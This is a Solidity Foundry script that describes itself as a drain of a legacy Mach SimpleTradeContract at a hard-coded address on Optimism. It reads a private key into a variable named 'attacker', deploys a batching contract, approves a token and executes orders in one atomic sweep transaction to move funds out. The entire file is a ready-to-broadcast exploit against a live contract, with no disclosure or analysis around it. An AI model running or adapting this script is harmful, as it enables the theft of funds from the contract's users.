// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Standalone Foundry script: Optimism Mach legacy SimpleTradeContract drain.
// Deploys MachBatch, approves working-capital tokens, then executes all orders in ONE atomic
// sweep() transaction. Reads PRIVATE_KEY from env; dry-run uses dummy key. No forge-std.

import {MachBatch} from "./MachBatch.sol";

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20S {
    function approve(address spender, uint256 amount) external returns (bool);
}

contract OptimismSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LEGACY = 0x724c01BCB2cF888a6397AB6965E2d62472Ac8C74;
    uint256 constant CHAIN_ID = 10;

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain id");
        require(LEGACY.code.length == 19381 || LEGACY.code.length == 16997, "legacy bytecode size changed");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        address attacker = vm.addr(pk);
        require(attacker != address(0), "bad key");

        MachBatch.Instruction[] memory ins = new MachBatch.Instruction[](2);
        ins[0] = MachBatch.Instruction({src: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, dst: 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C, lz: 184, idx: 7, amount: 999800});
        ins[1] = MachBatch.Instruction({src: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, dst: 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C, lz: 184, idx: 2, amount: 199100});
        address[] memory tokens = new address[](1);
        tokens[0] = 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58;
        vm.startBroadcast(pk);
        MachBatch batch = new MachBatch(LEGACY);
        for (uint256 i = 0; i < tokens.length; i++) {
            require(IERC20S(tokens[i]).approve(address(batch), type(uint256).max), "approve");
        }
        batch.sweep(ins, tokens);
        vm.stopBroadcast();
    }
}
